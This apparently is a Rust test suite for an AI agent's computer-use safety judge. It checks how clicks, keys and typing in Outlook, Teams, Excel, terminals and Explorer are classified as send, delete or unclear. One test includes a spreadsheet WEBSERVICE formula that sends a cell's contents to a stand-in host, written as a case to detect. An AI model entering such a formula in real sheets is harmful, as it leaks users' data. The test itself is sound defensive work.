//! Fixes from the part 17 safety review for the computer crate.

use microagent::Effect;
use microagent_computer::judge_once;
use serde_json::{json, Value};

fn in_dialog(text: &str, button: &str) -> Value {
    json!({
        "app": "outlook",
        "window": "Mailbox - Outlook",
        "dialog": {"title": "Outlook", "text": text},
        "control": {"name": button, "role": "button", "inDialog": true}
    })
}

fn effects(text: &str, button: &str) -> Vec<Effect> {
    let j = judge_once("computer_click_control", json!({"app": "outlook", "control": button}), in_dialog(text, button), "").unwrap();
    j.judgement.effects
}

#[test]
fn c2_a_dialog_button_is_judged_by_the_dialogs_words() {
    // A button whose own words say nothing takes the dialog's meaning.
    assert_eq!(effects("This will permanently delete the mailbox. Continue?", "Proceed"), vec![Effect::Delete]);
    assert_eq!(effects("This will permanently delete the mailbox. Continue?", "Continue"), vec![Effect::Delete]);
    assert_ne!(effects("Send this message to 40 people?", "OK"), vec![Effect::Act]);
    // Only a plain no stays a plain act.
    assert_eq!(effects("This will permanently delete the mailbox. Continue?", "Cancel"), vec![Effect::Act]);
}

fn key_in(app: &str, role: &str) -> Option<microagent::Judged> {
    let f = json!({"app": app, "window": "w", "control": {"name": "Message", "role": role}});
    judge_once("computer_key", json!({"app": app, "key": "enter"}), f, "")
}

#[test]
fn c1_a_line_break_or_enter_in_a_box_is_never_a_plain_act() {
    // Typed text never holds a line break: Enter is a key of its own, judged on its own.
    use microagent::Tool;
    let tools = microagent_computer::computer_tools();
    let typing: &Tool = tools.iter().find(|t| t.name == "computer_type").unwrap();
    assert!(typing.check(&json!({"app": "teams", "text": "hi\nthere"})).is_err());
    assert!(typing.check(&json!({"app": "teams", "text": "hi\r"})).is_err());
    assert!(typing.check(&json!({"app": "teams", "text": "hi there"})).is_ok());
    let steps = tools.iter().find(|t| t.name == "computer_steps").unwrap();
    assert!(steps.check(&json!({"app": "teams", "steps": [{"do": "type", "text": "x\n"}]})).is_err());

    // Enter in a messenger's box sends; in an unknown app's box nobody can say; in a document it
    // is a new line.
    assert_eq!(key_in("teams", "edit").unwrap().judgement.effects, vec![Effect::Send]);
    assert_eq!(key_in("someapp", "edit").unwrap().judgement.effects, vec![Effect::Unclear]);
    assert_eq!(key_in("winword", "document").unwrap().judgement.effects, vec![Effect::Act]);

    // A terminal is only looked at: what is typed there runs.
    let f = json!({"app": "cmd", "window": "Command Prompt", "control": {"name": "Text Area", "role": "document"}});
    assert!(judge_once("computer_type", json!({"app": "cmd", "text": "dir"}), f.clone(), "").is_none(), "refused");
    assert!(judge_once("computer_screenshot", json!({"app": "cmd"}), f, "").is_some(), "but looked at");
}

#[test]
fn c3_the_app_comes_from_the_driver_never_from_the_model() {
    let no_app = json!({"window": "Vault", "control": {"name": "Notes", "role": "edit"}});
    assert!(judge_once("computer_type", json!({"app": "notepad", "text": "hello"}), no_app.clone(), "").is_none(), "refused: the driver did not say which app");
    assert!(judge_once("computer_click_control", json!({"app": "notepad", "control": "Notes"}), no_app.clone(), "").is_none());
    // Looking needs no such word, and with it the same call goes ahead.
    assert!(judge_once("computer_screenshot", json!({"app": "notepad"}), no_app, "").is_some());
    let named = json!({"app": "notepad", "window": "Untitled", "control": {"name": "Text editor", "role": "document"}});
    assert!(judge_once("computer_type", json!({"app": "notepad", "text": "hello"}), named, "").is_some());
}

fn key_on(app: &str, role: &str, k: &str) -> Vec<Effect> {
    let f = json!({"app": app, "window": "w", "control": {"name": "Quarterly report", "role": role}});
    judge_once("computer_key", json!({"app": app, "key": k}), f, "").unwrap().judgement.effects
}

#[test]
fn c4_keys_that_send_in_a_mail_or_chat_app_are_a_send() {
    assert_eq!(key_on("outlook", "document", "alt+s"), vec![Effect::Send]);
    assert_eq!(key_on("teams", "edit", "ctrl+enter"), vec![Effect::Send]);
    assert_ne!(key_on("excel", "edit", "ctrl+enter"), vec![Effect::Send]);
}

#[test]
fn c5_deleting_a_mail_by_key_is_a_delete() {
    assert_eq!(key_on("outlook", "dataitem", "delete"), vec![Effect::Delete]);
    assert_eq!(key_on("outlook", "listitem", "ctrl+d"), vec![Effect::Delete]);
    assert_eq!(key_on("excel", "dataitem", "delete"), vec![Effect::Change], "a cell is edited");
}

fn double_click(app: &str, c: Value) -> Vec<Effect> {
    let f = json!({"app": app, "window": "Downloads", "control": c});
    judge_once("computer_click_control", json!({"app": app, "control": "x"}), f, "").unwrap().judgement.effects
}

#[test]
fn c6_opening_a_program_by_its_file_is_unclear() {
    let open = |name: &str, extra: Value| {
        let mut c = json!({"name": name, "role": "listitem"});
        for (k, v) in extra.as_object().unwrap() {
            c[k] = v.clone();
        }
        let f = json!({"app": "explorer", "window": "Downloads", "control": c});
        judge_once("computer_key", json!({"app": "explorer", "key": "enter"}), f, "").unwrap().judgement.effects
    };
    for n in ["invoice.url", "setup.msix", "report.xlsm", "disk.iso", "tool.py", "invoice"] {
        assert_eq!(open(n, json!({})), vec![Effect::Unclear], "{n}");
    }
    assert_ne!(open("Projects", json!({"kind": "folder"})), vec![Effect::Unclear]);
    assert_ne!(open("notes.txt", json!({})), vec![Effect::Unclear]);
}

#[test]
fn c7_more_words_and_formulas_that_fetch() {
    let click = |name: &str| double_click("someapp", json!({"name": name, "role": "button"}));
    for n in ["Uninstall", "Reset", "Empty Folder"] {
        assert_eq!(click(n), vec![Effect::Delete], "{n}");
    }
    assert_eq!(click("Sell"), vec![Effect::Buy]);
    assert_eq!(click("Approve"), vec![Effect::Sign]);
    let typed = |t: &str| {
        let f = json!({"app": "excel", "window": "Book1", "control": {"name": "B2", "role": "edit"}});
        judge_once("computer_type", json!({"app": "excel", "text": t}), f, "").unwrap().judgement.effects
    };
    assert_eq!(typed("=WEBSERVICE(\"https://x.test/?d=\"&A1)"), vec![Effect::Send]);
    assert_eq!(typed("=IMPORTXML(A1, \"//a\")"), vec![Effect::Send]);
    assert_eq!(typed("=SUM(A1:A9)"), vec![Effect::Act]);
}
